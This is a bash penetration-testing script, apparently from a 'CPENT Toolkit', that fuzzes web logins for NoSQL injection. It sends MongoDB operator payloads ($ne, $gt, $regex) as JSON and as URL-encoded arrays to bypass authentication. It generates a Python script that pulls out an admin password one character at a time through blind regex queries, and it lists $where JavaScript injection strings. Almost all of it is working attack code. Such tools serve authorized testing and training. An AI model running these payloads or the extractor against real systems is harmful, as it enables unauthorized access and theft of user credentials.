#!/usr/bin/env bash

# ============================================================
# CPENT Toolkit - NoSQL Injection & MongoDB Fuzzer
#
# Usage:
#   ./nosqli_tester.sh <TARGET_URL> [PARAM] [OUTPUT_DIR]
#
# Examples:
#   ./nosqli_tester.sh "http://10.10.10.10/login" "username"
#   ./nosqli_tester.sh "http://10.10.10.10/api/users" "id" ./nosql_out
#
# Authorized lab/assessment environments only.
# ============================================================

set -u

TARGET_URL="${1:-}"
PARAM="${2:-username}"
OUT="${3:-/tmp/nosqli_$(date +%s)}"

if [[ -z "$TARGET_URL" ]]; then
    echo "Usage: $0 <TARGET_URL> [PARAM_NAME] [OUTPUT_DIR]"
    echo "  Example: $0 'http://10.10.10.10/login' 'username'"
    exit 1
fi

mkdir -p "$OUT"

CYAN='\033[0;36m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
RED='\033[0;31m'; BLUE='\033[0;34m'; NC='\033[0m'

ok()   { echo -e "${GREEN}[+]${NC} $1"; }
warn() { echo -e "${YELLOW}[!]${NC} $1"; }
info() { echo -e "${BLUE}[*]${NC} $1"; }
hit()  { echo -e "${RED}[!!!]${NC} $1"; }
label(){ echo -e "\n${CYAN}━━━ $1 ━━━${NC}"; }

echo -e "${CYAN}"
echo "╔══════════════════════════════════════════════════════════╗"
echo "║          NOSQL INJECTION & MONGODB FUZZER                ║"
echo "║     Auth Bypass | Operator Injection | Blind Regex       ║"
echo "╚══════════════════════════════════════════════════════════╝"
echo -e "${NC}"
echo "Target URL : $TARGET_URL"
echo "Param Name : $PARAM"
echo "Output Dir : $OUT"
echo

# ─────────────────────────────────────────────
# 1. JSON-Based NoSQL Authentication Bypass
# ─────────────────────────────────────────────
label "1. JSON-BASED NOSQL AUTHENTICATION BYPASS"

PAYLOAD_JSON_NE='{"username":{"$ne":""},"password":{"$ne":""}}'
PAYLOAD_JSON_GT='{"username":{"$gt":""},"password":{"$gt":""}}'
PAYLOAD_JSON_REGEX='{"username":"admin","password":{"$regex":".*"}}'

info "Testing JSON operator injection ($ne, $gt, $regex)..."

RES_NE=$(curl -sk -X POST -H "Content-Type: application/json" -d "$PAYLOAD_JSON_NE" "$TARGET_URL" 2>/dev/null)
RES_REGEX=$(curl -sk -X POST -H "Content-Type: application/json" -d "$PAYLOAD_JSON_REGEX" "$TARGET_URL" 2>/dev/null)

if echo "$RES_NE $RES_REGEX" | grep -qiE 'token|jwt|success|logged|dashboard|welcome|admin'; then
    hit "NOSQL AUTHENTICATION BYPASS CONFIRMED!"
    echo "  Response excerpt:"
    echo "$RES_NE" | head -n 5
    echo "$RES_NE" > "$OUT/auth_bypass_hit.txt"
else
    info "Standard JSON $ne bypass did not return immediate auth indicators."
fi
echo

# ─────────────────────────────────────────────
# 2. URL-Encoded Array Parameter Injection
# ─────────────────────────────────────────────
label "2. URL-ENCODED PARAMETER ARRAY INJECTION"

# Test username[$ne]=null&password[$ne]=null
PAYLOAD_URLENC="username[\$ne]=1&password[\$ne]=1"
RES_URLENC=$(curl -sk -X POST -d "$PAYLOAD_URLENC" "$TARGET_URL" 2>/dev/null)

if echo "$RES_URLENC" | grep -qiE 'token|jwt|success|logged|dashboard|welcome|admin'; then
    hit "URL-ENCODED NOSQL AUTH BYPASS CONFIRMED! (username[\$ne]=1&password[\$ne]=1)"
    echo "$RES_URLENC" > "$OUT/url_bypass_hit.txt"
fi
echo

# ─────────────────────────────────────────────
# 3. Blind Data Extraction Reference (Python Script)
# ─────────────────────────────────────────────
label "3. BLIND NOSQL REGEX EXTRACTION SCRIPT"

EXTRACT_SCRIPT="$OUT/nosql_blind_extract.py"

cat << 'PYEOF' > "$EXTRACT_SCRIPT"
#!/usr/bin/env python3
# Blind NoSQL ($regex) Password / Data Extractor
import requests, string, sys

target_url = sys.argv[1] if len(sys.argv) > 1 else "http://10.10.10.10/login"
known_user = "admin"
charset = string.ascii_letters + string.digits + "!@#$%^&*()_+-="
extracted_password = ""

print(f"[*] Starting Blind NoSQL extraction for user '{known_user}' at {target_url}...")

while True:
    found_char = False
    for char in charset:
        test_regex = f"^{extracted_password}{char}.*"
        payload = {"username": known_user, "password": {"$regex": test_regex}}
        
        try:
            r = requests.post(target_url, json=payload, timeout=5)
            # Adapt condition: check if request indicates success/redirect
            if "success" in r.text.lower() or r.status_code == 302 or "logged_in" in r.cookies:
                extracted_password += char
                print(f"[+] Password found so far: {extracted_password}")
                found_char = True
                break
        except Exception:
            pass
            
    if not found_char:
        print(f"\n[✓] Finished extraction. Full password: {extracted_password}")
        break
PYEOF

chmod +x "$EXTRACT_SCRIPT"
ok "Generated automated blind extraction script → $EXTRACT_SCRIPT"
echo

# ─────────────────────────────────────────────
# 4. MongoDB JavaScript Injection ($where)
# ─────────────────────────────────────────────
label "4. MONGODB $WHERE JAVASCRIPT INJECTION"
cat << 'WHEREGUIDE'
  [1] Boolean Injections via $where:
    username' || '1'=='1
    username' || 1==1//
    username'; return true; var x='

  [2] Time-Based Sleep in MongoDB $where:
    username' || sleep(5000)//
    username'; sleep(5000); var x='
WHEREGUIDE

echo
ok "NoSQL assessment completed."
